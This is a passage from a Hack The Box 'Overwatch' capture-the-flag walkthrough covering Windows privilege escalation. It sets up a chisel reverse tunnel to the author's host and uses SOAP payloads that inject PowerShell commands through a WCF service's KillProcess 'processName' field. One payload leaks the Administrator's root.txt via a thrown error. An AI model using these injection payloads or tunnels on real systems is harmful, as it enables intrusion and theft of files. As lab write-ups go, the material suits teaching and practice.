*Evil-WinRM* PS C:\Users\sqlmgmt\Documents> cat ../Desktop/user.txt
<USER FLAG>
```  

> [!success] User Owned
> User owned! Let's move on.


## Privilege Escalation  

### WinPEAS.exe  

Runing `winPEAS` didn't show any vulnerabilities or weird privileges..etc.  

BUT, remember that internal Monitoring service we mentionned when we found the `overwatch.exe.config`? That's our target.  

### Internal Monitoring Service  

We need to port forward that service (it is confimed running). For that I used `chisel`:  

```exegol  
chisel server -p 9001 --reverse
```  

And on the target:

```target  
*Evil-WinRM* PS C:\Users\sqlmgmt\Documents> .\chisel.exe client <MY-IP>:9001 R:8000:127.0.0.1:8000
```  

Visiting `http://localhost:8000/MonitorService`  Give us this web page:  

![Internal Service](htb-overwatch-4.png)  

As it is said, let's aim for that `http://127.0.0.1:8000/MonitorService\?singleWsdl`.  

```bash  
$ curl http://127.0.0.1:8000/MonitorService\?singleWsdl -o monitor.wsdl
```  

This was a very verbose output.  

This URL triggers the service to generate a WSDL (Web Services Description Language) file, which is essentially the "instruction manual" for the service. Unlike a standard web page, this output is a structured XML document that defines every function the service supports, the parameters they require, and the exact format needed to communicate with them.

Key Elements in the WSDL Output:  

- `wsdl:operation name="KillProcess"`: This is the most critical find. It revealed the existence of an "Action" that interacts with the OS. Given the service's likely high privileges, this became our primary injection target.

- `soap:operation soapAction="..."`: This provided the exact SOAPAction header (http://tempuri.org/IMonitoringService/KillProcess) required in our curl request. Without this, the server would not know which internal function to trigger.

- `xs:element name="processName"`: Inside the <wsdl:types> section, this defined the input variable. Knowing that it expected a string allowed us to craft a payload that broke out of the string context using a semicolon (;) to achieve command injection.

- `xmlns:tns="http://tempuri.org/"`: This confirmed the Target Namespace, which is necessary for the XML envelope to be properly "routed" by the WCF dispatcher.  

Here is more about [SOAP](https://www.techtarget.com/searchapparchitecture/definition/SOAP-Simple-Object-Access-Protocol) and [XML SOAP](https://www.w3schools.com/xml/xml_soap.asp)  

### Tuning our payload on-error  

#### First payload - Triggering Rrrors

I tried crafting an initial payload to test for the return:  

```xml  
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:tem="http://tempuri.org/">
   <soapenv:Header/>
   <soapenv:Body>
      <tem:KillProcess>
         <tem:processName>whatever &amp; whoami &gt; C:\Users\sqlmgmt\Documents\out.txt</tem:processName>
      </tem:KillProcess>
   </soapenv:Body>
</soapenv:Envelope>
```  

And then send it:  

```bash  
curl -X POST -H "Content-Type: text/xml; charset=utf-8" \
-H "SOAPAction: \"http://tempuri.org/IMonitoringService/KillProcess\"" \
-d @payload.xml \
http://127.0.0.1:8000/MonitorService
```  

Which return great clue:  

```bash  
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body><KillProcessResponse xmlns="http://tempuri.org/"><KillProcessResult>Error: At line:1 char:34&#xD;
+ Stop-Process -Name something.exe &amp; whoami &gt; C:\Users\sqlmgmt\Document ...&#xD;
+                                  ~
The ampersand (&amp;) character is not allowed. The &amp; operator is reserved for future use; wrap an ampersand in double quotation marks ("&amp;") to pass it as part of a string.</KillProcessResult></KillProcessResponse></s:Body></s:Envelope>#                                                             
```  

Which shows the powershell backend executing our payload. This allows us to fine tune our payload based on the returned errors.  

#### A better Payload - Sucessful Redirection  

```xml  
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:tem="http://tempuri.org/">
   <soapenv:Header/>
   <soapenv:Body>
      <tem:KillProcess>
         <tem:processName>calc; whoami > C:\Users\sqlmgmt\Documents\out.txt</tem:processName>
      </tem:KillProcess>
   </soapenv:Body>
</soapenv:Envelope>
```  

And then send it:  

```bash  
$ curl -X POST -H "Content-Type: text/xml; charset=utf-8" \
-H "SOAPAction: \"http://tempuri.org/IMonitoringService/KillProcess\"" \
-d @payload.xml \
http://127.0.0.1:8000/MonitorService
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body><KillProcessResponse xmlns="http://tempuri.org/"><KillProcessResult>&#xD;
</KillProcessResult></KillProcessResponse></s:Body></s:Envelope># 

*Evil-WinRM* PS C:\Users\sqlmgmt\Documents> ls


    Directory: C:\Users\sqlmgmt\Documents


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         1/24/2026   5:41 PM       10612224 chisel.exe
-a----         1/24/2026   6:16 PM              0 out.txt
-a----         1/24/2026   5:23 PM       10170880 winPEASx64.exe
-a----         1/24/2026   5:17 PM          40344 winPEASx86.exe


cat *Evil-WinRM* PS C:\Users\sqlmgmt\Documents> cat "C:/Users/sqlmgmt/Documents/out.txt"
*Evil-WinRM* PS C:\Users\sqlmgmt\Documents> 
```

> [!important]+ Sucessful Execution
> Upon seeing a succesful execution of the script and we have created `out.txt`, I aimed for a reverse shell. This was a **great mistake**. All the payloads failed, when I should've just aimed at reading the content of `C:\Users\Administrator\Desktop\root.txt`.  

#### Root Flag  

> [!info]+ My way to read the flag.
> The tricky part is that trying to read the content of the file, copying it or moving it will fail. This could be evaded using the Powershel `throw` statement.
  

```xml
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:tem="http://tempuri.org/">
       <soapenv:Header/>
          <soapenv:Body>
                    <tem:KillProcess>
                                 <tem:processName>dummy; $f=Get-Content C:\Users\Administrator\Desktop\root.txt; throw $f #</tem:processName>
                                       </tem:KillProcess>
                                          </soapenv:Body>
                                      </soapenv:Envelope>
```  

By using throw `$f`, I intentionally crashed the PowerShell script and forced the variable `$f` (which held the flag) into the error message. Because the WCF service is configured to return backend errors to the user for debugging purposes, it "leaked" the flag directly into the SOAP response.  

```bash  
$ curl -X POST -H "Content-Type: text/xml; charset=utf-8" \
-H "SOAPAction: \"http://tempuri.org/IMonitoringService/KillProcess\"" \
-d @payload.xml \
http://127.0.0.1:8000/MonitorService


<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body><KillProcessResponse xmlns="http://tempuri.org/"><KillProcessResult>Error: <ROOT FLAG></KillProcessResult></KillProcessResponse></s:Body></s:Envelope>#    
```  

> [!success] Rooted
> Rooted! Great interesting machine. GG to the Author!
